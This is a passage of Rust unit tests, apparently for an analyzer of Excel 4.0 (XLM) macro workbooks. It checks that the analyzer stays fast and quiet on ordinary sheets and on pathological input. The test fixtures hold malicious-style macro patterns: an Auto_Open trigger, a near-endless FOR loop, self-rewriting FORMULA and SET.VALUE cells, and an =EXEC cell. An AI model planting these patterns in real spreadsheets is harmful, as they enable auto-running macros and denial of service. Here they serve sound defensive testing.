            ("D5".into(), "=RETURN()".into()),
            ("D6".into(), "=FOR(\"i\",1,1E+300)".into()),
        ];
        for row in 1..=300 {
            cells.push((
                format!("E{row}"),
                "=IF(NOW()>1,SET.VALUE(H2,H2&\"b\"),SET.VALUE(H3,1))".into(),
            ));
            cells.push((format!("F{row}"), "=IF(NOW()>1)".into()));
        }
        let cells: Vec<(&str, &str)> = cells
            .iter()
            .map(|(at, text)| (at.as_str(), text.as_str()))
            .collect();
        for start in ["A1", "B1", "C1", "D1", "D6", "E1", "F1"] {
            let mut book = book(&[("Macro1", true, &cells)]);
            let (row, column) = xlm::cell_at(start, None).unwrap();
            book.name(
                "Auto_Open",
                Some(Expr::Cell {
                    sheet: Sheet::Same,
                    row,
                    column,
                }),
            );
            examined(book);
        }
        assert!(started.elapsed().as_secs() < 30, "{:?}", started.elapsed());
    }

    fn book_of_texts(texts: &[&str]) -> Book {
        let mut book = Book::default();
        let page = book.sheet("Sheet1", "", false, false);
        for (row, text) in texts.iter().enumerate() {
            book.value((page, row as u32, 0), Value::Text(text.to_string()));
        }
        book
    }

    #[test]
    fn ordinary_sheets_and_endless_formulas_do_no_harm() {
        // Numbers that are no text, and text that is not shifted
        let rows: Vec<(String, String)> = (0..300)
            .map(|row| (format!("A{}", row + 1), (32 + row * 7 % 95).to_string()))
            .collect();
        let cells: Vec<(&str, &str)> = rows
            .iter()
            .map(|(at, code)| (at.as_str(), code.as_str()))
            .collect();
        let features = examined(book(&[("Sheet1", false, &cells)]));
        assert!(features.indicators.is_empty());
        let features = examined(book_of_texts(&[
            "12345678901234567890",
            "an ordinary line of text",
        ]));
        assert!(features.indicators.is_empty());

        // Cells that name each other, a cell that doubles another many times over, and a
        // formula that writes itself anew on every pass
        let mut cells: Vec<(String, String)> = (1..40)
            .map(|row| (format!("B{row}"), format!("=B{}&B{}", row + 1, row + 1)))
            .collect();
        cells.push(("B40".into(), "=REPT(\"ab\",40)".into()));
        cells.push(("A1".into(), "=A2&\"x\"".into()));
        cells.push(("A2".into(), "=A1&\"y\"".into()));
        cells.push((
            "A3".into(),
            "=FORMULA(\"=FORMULA(\"\"x\"\"&R3C3,R3C3)\",R4C1)".into(),
        ));
        cells.push(("C3".into(), "x".into()));
        cells.push(("A5".into(), "=EXEC(B1)".into()));
        let cells: Vec<(&str, &str)> = cells
            .iter()
            .map(|(at, formula)| (at.as_str(), formula.as_str()))
            .collect();
        let features = examined(book(&[("Macro1", true, &cells)]));
        assert!(features.has("xlm_worked_out"));
        assert!(evidence(&features, "xlm_worked_out")
            .iter()
            .all(|line| line.len() <= 220));
    }
}
